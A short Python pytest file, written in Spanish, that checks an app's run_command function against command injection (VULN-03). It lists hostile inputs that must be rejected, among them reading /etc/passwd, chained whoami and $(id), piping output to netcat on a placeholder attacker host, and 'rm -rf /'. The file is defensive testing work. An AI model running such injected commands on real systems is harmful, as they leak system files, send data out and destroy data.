"""Pruebas de seguridad para VULN-03 (Command Injection)."""

import pytest

from app.secure_command import CommandNotAllowedError, run_command


def test_accion_permitida():
    assert run_command("sistema").strip() != ""


@pytest.mark.parametrize(
    "payload",
    [
        "ls",
        "fecha; cat /etc/passwd",
        "fecha && whoami",
        "usuario | nc atacante 4444",
        "$(id)",
        "rm -rf /",
    ],
)
def test_comando_no_permitido(payload):
    with pytest.raises(CommandNotAllowedError):
        run_command(payload)
